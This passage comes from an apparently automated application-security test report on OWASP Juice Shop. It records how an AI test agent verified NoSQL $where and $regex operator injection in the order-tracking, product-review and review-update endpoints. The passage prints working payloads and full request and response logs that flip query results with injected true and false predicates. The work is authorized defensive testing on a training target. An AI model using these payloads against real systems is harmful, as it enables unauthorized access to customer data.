**Control · step 21** · `GET /rest/products/1%20%26%26%20%28683129%21%3D%3D683129%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Repeat second false predicate variant empties result
```

```http
GET /rest/products/1 && (683129!==683129)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/:id/reviews` as code.
- **Test** — Recorded 13 HTTP responses, including responses to true and false conditions. Request entries without a recorded response: 1.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/:id/reviews
Template   1 && {{predicate}}
Responses  baseline 200, 395 B; crafted 500 · 500, 2552 B · 200, 395 B · 200, 30 B

the agent said: "The :id path parameter is concatenated directly (not inside quotes) into a server-side $where JS predicate (this.product == <id>), allowing boolean-based injection that changes whether reviews are returned."
```

</details>

Cross-run key `routes/showproductreviews.ts|CWE-943` · files: `evidence/T-044-d64977c3a3d4b86e-exchanges.json`, `evidence/T-044-d64977c3a3d4b86e-poc.har`, `evidence/T-044-d64977c3a3d4b86e-nosql-where-injection-in-product-reviews-http-1.png`, `evidence/T-044-d64977c3a3d4b86e-nosql-where-injection-in-product-reviews-http-2.png` · [test details](#details-t-044)

<a id="t-045"></a>
#### 🟥 T-045 · NoSQL $where injection in order tracking and product reviews

**Verified** · confidence medium · **🟠 High → 🔴 Critical**

**What the test showed:** The response followed the Verifier's fresh control values for the declared input.

**Limits:** 2 of 2 locations tested. Confirmed at `routes/trackOrder.ts:18`, `routes/showProductReviews.ts:36`. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-045)

##### 🟥 Location routes/trackOrder.ts:18 · variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟠 High → 🔴 Critical** | CWE-943 · injection | not-reviewed | 2026-12-24 10:55 UTC | [F-045](../assessment/appsec-assessment-juice-shop-standard.html#t-045) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 24, 29: "hHQpPLub8oyhLiCQw"; true condition, steps 25, 27, 30, 32: "hHQpPLub8oyhLiCQw"; false condition, steps 26, 28, 31, 33: 200, a different answer. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, The browser read neither the cited resource nor another response with a selected value that carries the finding's marker, or the page did not show it.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/track-order/vrf126efc8c-nonexistent%27` | anonymous | 500, 2564 bytes |
| 8 | `GET /rest/track-order/vrf126efc8c-nonexistent` | anonymous | 200, 67 bytes |
| 9 | `GET /rest/track-order/vrf126efc8c-nonexistent%27%20%26%26%20%28389194%3D%3D%3D389194%29%2…` | anonymous | 200, 100 bytes |
| 10 | `GET /rest/track-order/vrf126efc8c-nonexistent%27%20%26%26%20%28389194%3D%3D%3D392890%29%2…` | anonymous | 200, 100 bytes |
| 11 | `GET /rest/track-order/vrf126efc8c-nonexistent%27%20%26%26%20%28392890%21%3D%3D389194%29%2…` | anonymous | 200, 100 bytes |
| 12 | `GET /rest/track-order/vrf126efc8c-nonexistent%27%20%26%26%20%28392890%21%3D%3D392890%29%2…` | anonymous | 200, 100 bytes |
| 13 | `GET /rest/track-order/vrf126efc8c-nonexistent` | anonymous | 200, 67 bytes |
| 14 | `GET /rest/track-order/vrf126efc8c-nonexistent%27%20%26%26%20%28389194%3D%3D%3D389194%29%2…` | anonymous | 200, 100 bytes |
| 15 | `GET /rest/track-order/vrf126efc8c-nonexistent%27%20%26%26%20%28389194%3D%3D%3D392890%29%2…` | anonymous | 200, 100 bytes |
| 16 | `GET /rest/track-order/vrf126efc8c-nonexistent%27%20%26%26%20%28392890%21%3D%3D389194%29%2…` | anonymous | 200, 100 bytes |
| 17 | `GET /rest/track-order/vrf126efc8c-nonexistent%27%20%26%26%20%28392890%21%3D%3D392890%29%2…` | anonymous | 200, 100 bytes |
| 21 | `GET /rest/order-history` | account-1 | 200, 30 bytes |
| 22 | `GET /rest/order-history` | admin-1 | 200, 594 bytes |
| **24** | `GET /rest/track-order/5267-12dc8c4c9d344ecd` | anonymous | 200, 351 bytes |
| **25** | `GET /rest/track-order/5267-12dc8c4c9d344ecd%27%20%26%26%20%28130539%3D%3D%3D130539%29%20%…` | anonymous | 200, 351 bytes |
| … | 9 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-045-fc9f6a83fd83a1c4-nosql-where-injection-in-order-tracking-and-product-reviews-http-1.png](evidence/T-045-fc9f6a83fd83a1c4-nosql-where-injection-in-order-tracking-and-product-reviews-http-1.png)

![Evidence image evidence/T-045-fc9f6a83fd83a1c4-nosql-where-injection-in-order-tracking-and-product-reviews-http-2.png](evidence/T-045-fc9f6a83fd83a1c4-nosql-where-injection-in-order-tracking-and-product-reviews-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-045-fc9f6a83fd83a1c4-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 24, which is not an exact quote from its recorded answer; the excerpt of step 25, which is not an exact quote from its recorded answer; the excerpt of step 27, which is not an exact quote from its recorded answer; mark 3, which is not in the answer shown of step 24. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 29, 30, 31, 32, 33.

```text
Test agent's account: Unauthenticated GET /rest/track-order/{id} builds a MongoDB $where JS expression from the id path parameter. Injecting a boolean predicate into the id lets an attacker control whether the real order record is returned (true) or only the raw injected string is echoed back (false), proving arbitrary JS predicate execution in the $where context.
```

**Normal request · step 24** · `GET /rest/track-order/5267-12dc8c4c9d344ecd` as anonymous → 200, 351 bytes

```text
Test agent: Baseline request with a real order id
```

```http
GET /rest/track-order/5267-12dc8c4c9d344ecd HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 25** · `GET /rest/track-order/5267-12dc8c4c9d344ecd%27%20%26%26%20%28130539%3D%3D%3D130539%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Injected true predicate appended to id
⟦5267-12dc8c4c9d344ecd' && (130539===130539) && 'x'=='x⟧: injected true JS predicate in id path segment
```

```http
GET /rest/track-order/⟦5267-12dc8c4c9d344ecd' && (130539===130539) && 'x'=='x⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Outcome · step 26** · `GET /rest/track-order/5267-12dc8c4c9d344ecd%27%20%26%26%20%28130539%3D%3D%3D131603%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Injected false predicate breaks the $where match
⟦"orderId":"5267-12dc8c4c9d344ecd' && (130539===131603) && 'x'=='x"⟧: false predicate: no real record matched, raw injected string echoed back
```

```http
GET /rest/track-order/5267-12dc8c4c9d344ecd' && (130539===131603) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{⟦"orderId":"5267-12dc8c4c9d344ecd' && (130539===131603) && 'x'=='x"⟧}]}
```

**Control · step 27** · `GET /rest/track-order/5267-12dc8c4c9d344ecd%27%20%26%26%20%28131603%21%3D%3D130539%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Second true predicate pair repeats the real-record result
```

```http
GET /rest/track-order/5267-12dc8c4c9d344ecd' && (131603!==130539) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 28** · `GET /rest/track-order/5267-12dc8c4c9d344ecd%27%20%26%26%20%28131603%21%3D%3D131603%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Second false predicate pair repeats the fallback-echo result
```

```http
GET /rest/track-order/5267-12dc8c4c9d344ecd' && (131603!==131603) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-12dc8c4c9d344ecd' && (131603!==131603) && 'x'=='x"}]}
```

**Normal request · step 29** (baseline input) · `GET /rest/track-order/5267-12dc8c4c9d344ecd` as anonymous → 200, 351 bytes

```http
GET /rest/track-order/5267-12dc8c4c9d344ecd HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-12dc8c4c9d344ecd","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"3","delivered":false,"_id":"hHQpPLub8oyhLiCQw"}]}
```

**Attack · step 30** (true condition) · `GET /rest/track-order/5267-12dc8c4c9d344ecd%27%20%26%26%20%28130539%3D%3D%3D130539%29%20%…` as anonymous → 200, 351 bytes

```text
Compared with the false condition in step 31: same status 200; 17 of 18 JSON values differ, e.g. /data/0/orderId: "5267-12dc8c4c9d344ecd' && (130539===131603) && 'x'=='x" → "5267-12dc8c4c9d344ecd"; /data/0/email: absent → "*dm*n@j**c*-sh.*p".
```

```http
GET /rest/track-order/5267-12dc8c4c9d344ecd%27%20%26%26%20%28130539%3D%3D%3D130539%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-12dc8c4c9d344ecd","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"3","delivered":false,"_id":"hHQpPLub8oyhLiCQw"}]}
```

**Attack · step 31** (false condition) · `GET /rest/track-order/5267-12dc8c4c9d344ecd%27%20%26%26%20%28130539%3D%3D%3D131603%29%20%…` as anonymous → 200, 98 bytes

```text
Compared with the normal request in step 24: same status 200; 17 of 18 JSON values differ, e.g. /data/0/orderId: "5267-12dc8c4c9d344ecd" → "5267-12dc8c4c9d344ecd' && (130539===131603) && 'x'=='x"; /data/0/email: "*dm*n@j**c*-sh.*p" → absent.
```

```http
GET /rest/track-order/5267-12dc8c4c9d344ecd%27%20%26%26%20%28130539%3D%3D%3D131603%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-12dc8c4c9d344ecd' && (130539===131603) && 'x'=='x"}]}
```

**Attack · step 32** (true condition, second form) · `GET /rest/track-order/5267-12dc8c4c9d344ecd%27%20%26%26%20%28131603%21%3D%3D130539%29%20%…` as anonymous → 200, 351 bytes

```text
Compared with the false condition, second form in step 33: same status 200; 17 of 18 JSON values differ, e.g. /data/0/orderId: "5267-12dc8c4c9d344ecd' && (131603!==131603) && 'x'=='x" → "5267-12dc8c4c9d344ecd"; /data/0/email: absent → "*dm*n@j**c*-sh.*p".
```

```http
GET /rest/track-order/5267-12dc8c4c9d344ecd%27%20%26%26%20%28131603%21%3D%3D130539%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-12dc8c4c9d344ecd","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"3","delivered":false,"_id":"hHQpPLub8oyhLiCQw"}]}
```

**Attack · step 33** (false condition, second form) · `GET /rest/track-order/5267-12dc8c4c9d344ecd%27%20%26%26%20%28131603%21%3D%3D131603%29%20%…` as anonymous → 200, 98 bytes

```text
Compared with the normal request in step 24: same status 200; 17 of 18 JSON values differ, e.g. /data/0/orderId: "5267-12dc8c4c9d344ecd" → "5267-12dc8c4c9d344ecd' && (131603!==131603) && 'x'=='x"; /data/0/email: "*dm*n@j**c*-sh.*p" → absent.
```

```http
GET /rest/track-order/5267-12dc8c4c9d344ecd%27%20%26%26%20%28131603%21%3D%3D131603%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-12dc8c4c9d344ecd' && (131603!==131603) && 'x'=='x"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/{id}` as code.
- **Test** — Recorded 23 HTTP responses, including responses to true and false conditions. Request entries without a recorded response: 1.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/{id}
Template   5267-12dc8c4c9d344ecd' && {{predicate}} && 'x'=='x
Responses  baseline 200, 67 B · 200, 351 B; crafted 500 · 200, 100 B · 200, 351 B · 200, 98 B

the agent said: "Using a real order id as baseline, the $where predicate injection should let a true predicate return the real order's data while a false predicate returns only the fallback echo, proving unsanitized interpolation into $where."
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-045-fc9f6a83fd83a1c4-exchanges.json`, `evidence/T-045-fc9f6a83fd83a1c4-poc.har`, `evidence/T-045-fc9f6a83fd83a1c4-nosql-where-injection-in-order-tracking-and-product-revie…`, `evidence/T-045-fc9f6a83fd83a1c4-nosql-where-injection-in-order-tracking-and-product-revie…`

##### ▫ Location routes/trackOrder.ts:18 · variant-003

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | **🟠 High → 🔴 Critical** | CWE-943 · injection | [F-045](../assessment/appsec-assessment-juice-shop-standard.html#t-045) |

**Why not confirmed:** Not tested: this location was already confirmed through variant-001.

- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.

Cross-run key `routes/trackorder.ts|CWE-943`

##### 🟥 Location routes/showProductReviews.ts:36 · variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟠 High → 🔴 Critical** | CWE-943 · injection | not-reviewed | 2026-12-24 13:08 UTC | [F-045](../assessment/appsec-assessment-juice-shop-standard.html#t-045) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 13, 18: text present; true condition, steps 14, 16, 19, 21: text present; false condition, steps 15, 17, 20, 22: text absent. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 4 | `GET /rest/products/1%27/reviews` | anonymous | 500, 2568 bytes |
| 9 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 10 | `GET /rest/products/1%27%20%26%26%20%28139672%3D%3D%3D139672%29%20%26%26%20%271%27%3D%3D%2…` | anonymous | 500, 2548 bytes |
| **13** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **14** | `GET /rest/products/1%20%26%26%20%28737486%3D%3D%3D737486%29/reviews` | anonymous | 200, 395 bytes |
| **15** | `GET /rest/products/1%20%26%26%20%28737486%3D%3D%3D744400%29/reviews` | anonymous | 200, 30 bytes |
| **16** | `GET /rest/products/1%20%26%26%20%28744400%21%3D%3D737486%29/reviews` | anonymous | 200, 395 bytes |
| **17** | `GET /rest/products/1%20%26%26%20%28744400%21%3D%3D744400%29/reviews` | anonymous | 200, 30 bytes |
| **18** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **19** | `GET /rest/products/1%20%26%26%20%28737486%3D%3D%3D737486%29/reviews` | anonymous | 200, 395 bytes |
| **20** | `GET /rest/products/1%20%26%26%20%28737486%3D%3D%3D744400%29/reviews` | anonymous | 200, 30 bytes |
| **21** | `GET /rest/products/1%20%26%26%20%28744400%21%3D%3D737486%29/reviews` | anonymous | 200, 395 bytes |
| **22** | `GET /rest/products/1%20%26%26%20%28744400%21%3D%3D744400%29/reviews` | anonymous | 200, 30 bytes |

##### Evidence images

![Evidence image evidence/T-045-25a330bc6af5b6ff-nosql-where-injection-in-order-tracking-and-product-reviews-http-1.png](evidence/T-045-25a330bc6af5b6ff-nosql-where-injection-in-order-tracking-and-product-reviews-http-1.png)

![Evidence image evidence/T-045-25a330bc6af5b6ff-nosql-where-injection-in-order-tracking-and-product-reviews-http-2.png](evidence/T-045-25a330bc6af5b6ff-nosql-where-injection-in-order-tracking-and-product-reviews-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-045-25a330bc6af5b6ff-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Unauthenticated requests to /rest/products/{id}/reviews with a boolean JS predicate injected into the id path segment control the MongoDB $where query result: true predicates return the normal reviews list, false predicates return an empty list, confirming $where injection.
```

**Normal request · step 13** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Baseline request with unmodified id=1 returns two reviews
Verifier's observation: text present: "One of my favorites!"
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RFcEtT7xE3beBbdge","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"isfKQhCHRRG7WgZJK","liked":true}]}
```

**Attack · step 14** · `GET /rest/products/1%20%26%26%20%28737486%3D%3D%3D737486%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Injected id with true predicate (1 && (737486===737486)) returns same two reviews as baseline
Verifier's observation: text present: "One of my favorites!"
⟦1 && (737486===737486)⟧: injected true predicate in id path segment
```

```http
GET /rest/products/⟦1 && (737486===737486)⟧/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RFcEtT7xE3beBbdge","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"isfKQhCHRRG7WgZJK","liked":true}]}
```

**Outcome · step 15** · `GET /rest/products/1%20%26%26%20%28737486%3D%3D%3D744400%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Injected id with false predicate (1 && (737486===744400)) returns an empty list, proving the predicate is evaluated ser…
Verifier's observation: text absent: "One of my favorites!"
⟦1 && (737486===744400)⟧: injected false predicate in id path segment
⟦{"status":"success","data":[]}⟧: false predicate empties the review list
```

```http
GET /rest/products/⟦1 && (737486===744400)⟧/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"status":"success","data":[]}⟧
```

**Control · step 16** · `GET /rest/products/1%20%26%26%20%28744400%21%3D%3D737486%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Second true predicate pair (1 && (744400!==737486)) reproduces the baseline's full result again
Verifier's observation: text present: "One of my favorites!"
```

```http
GET /rest/products/1 && (744400!==737486)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RFcEtT7xE3beBbdge","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"isfKQhCHRRG7WgZJK","liked":true}]}
```

**Control · step 17** · `GET /rest/products/1%20%26%26%20%28744400%21%3D%3D744400%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Second false predicate pair (1 && (744400!==744400)) again returns empty list
Verifier's observation: text absent: "One of my favorites!"
```

```http
GET /rest/products/1 && (744400!==744400)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 18** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat baseline confirms stability
Verifier's observation: text present: "One of my favorites!"
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RFcEtT7xE3beBbdge","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"isfKQhCHRRG7WgZJK","liked":true}]}
```

**Control · step 19** · `GET /rest/products/1%20%26%26%20%28737486%3D%3D%3D737486%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat of true predicate #1 confirms stability
Verifier's observation: text present: "One of my favorites!"
```

```http
GET /rest/products/1 && (737486===737486)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RFcEtT7xE3beBbdge","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"isfKQhCHRRG7WgZJK","liked":true}]}
```

**Control · step 20** · `GET /rest/products/1%20%26%26%20%28737486%3D%3D%3D744400%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Repeat of false predicate #1 confirms stability
Verifier's observation: text absent: "One of my favorites!"
```

```http
GET /rest/products/1 && (737486===744400)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 21** · `GET /rest/products/1%20%26%26%20%28744400%21%3D%3D737486%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat of true predicate #2 confirms stability
Verifier's observation: text present: "One of my favorites!"
```

```http
GET /rest/products/1 && (744400!==737486)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RFcEtT7xE3beBbdge","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"isfKQhCHRRG7WgZJK","liked":true}]}
```

**Control · step 22** · `GET /rest/products/1%20%26%26%20%28744400%21%3D%3D744400%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Repeat of false predicate #2 confirms stability
Verifier's observation: text absent: "One of my favorites!"
```

```http
GET /rest/products/1 && (744400!==744400)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/{id}/reviews` as code.
- **Test** — Recorded 14 HTTP responses, including responses to true and false conditions. Request entries without a recorded response: 1.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/{id}/reviews
Template   1 && {{predicate}}
Responses  baseline 200, 395 B; crafted 500 · 500, 2548 B · 200, 395 B · 200, 30 B

the agent said: "id is concatenated unquoted after 'this.product == ', so injecting '1 && {{predicate}}' forms a valid JS boolean expression without needing quote-closing."
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-045-25a330bc6af5b6ff-exchanges.json`, `evidence/T-045-25a330bc6af5b6ff-poc.har`, `evidence/T-045-25a330bc6af5b6ff-nosql-where-injection-in-order-tracking-and-product-revie…`, `evidence/T-045-25a330bc6af5b6ff-nosql-where-injection-in-order-tracking-and-product-revie…`

<a id="t-094"></a>
#### 🟥 T-094 · NoSQL operator injection in review update — routes/updateProductReviews.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟡 Medium → 🟠 High** | CWE-943 · injection | not-reviewed | 2026-12-24 10:58 UTC | [F-094](../assessment/appsec-assessment-juice-shop-standard.html#t-094) |

**What the test showed:** NoSQL injection through id, because only a syntax break in id makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced '$regex', steps 6, 8: no engine error; syntax break '$regex', steps 5, 7: engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity Medium → High.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| **5** | `PATCH /rest/products/reviews` | account-1 | 500, 2673 bytes |
| **6** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| **7** | `PATCH /rest/products/reviews` | account-1 | 500, 2673 bytes |
| **8** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |

##### Evidence images

![Evidence image evidence/T-094-ec47846cdd9fe0bf-nosql-operator-injection-in-review-update-http-1.png](evidence/T-094-ec47846cdd9fe0bf-nosql-operator-injection-in-review-update-http-1.png)

![Evidence image evidence/T-094-ec47846cdd9fe0bf-nosql-operator-injection-in-review-update-http-3.png](evidence/T-094-ec47846cdd9fe0bf-nosql-operator-injection-in-review-update-http-3.png)

![Evidence image evidence/T-094-ec47846cdd9fe0bf-nosql-operator-injection-in-review-update-explanation-1.png](evidence/T-094-ec47846cdd9fe0bf-nosql-operator-injection-in-review-update-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-094-ec47846cdd9fe0bf-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 5, whose answer is withheld or not kept; the excerpt of step 6, whose answer is withheld or not kept; the excerpt of step 7, whose answer is withheld or not kept; the excerpt of step 8, whose answer is withheld or not kept.

```text
Test agent's account: An authenticated attacker sent the review id field as a MongoDB $regex operator object instead of a plain string. A broken regex value caused a backend engine error (500), while a valid regex object of the same shape was accepted (200), reproduced twice. This shows the id field is interpreted as a query operator, confirming NoSQL operator injection.
```

**Attack · step 5** · `PATCH /rest/products/reviews` as account-1 → 500, 2673 bytes

```text
Test agent: Broken $regex operator sent as id
Verifier's observation: engine error
⟦"id":{"$regex":"(vrf10cf4743ef431cc8"}⟧: Operator object with broken regex syntax in id
⟦HTTP/1.1 500 Internal Server Error⟧: Engine error only from the broken operator
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf10cf4743 test message",⟦"id":{"$regex":"(vrf10cf4743ef431cc8"}⟧}

⟦HTTP/1.1 500 Internal Server Error⟧

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: Balanced $regex operator sent as id
Verifier's observation: no engine error
⟦"id":{"$regex":"vrf10cf4743ef431cc8"}⟧: Same operator object with valid regex syntax in id
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf10cf4743 test message",⟦"id":{"$regex":"vrf10cf4743ef431cc8"}⟧}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 7** · `PATCH /rest/products/reviews` as account-1 → 500, 2673 bytes

```text
Test agent: Broken $regex operator repeated
Verifier's observation: engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf10cf4743 test message","id":{"$regex":"(vrf10cf4743ef431cc8"}}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Outcome · step 8** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: Balanced $regex operator repeated, confirming the pattern
Verifier's observation: no engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrf10cf4743 test message","id":{"$regex":"vrf10cf4743ef431cc8"}}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

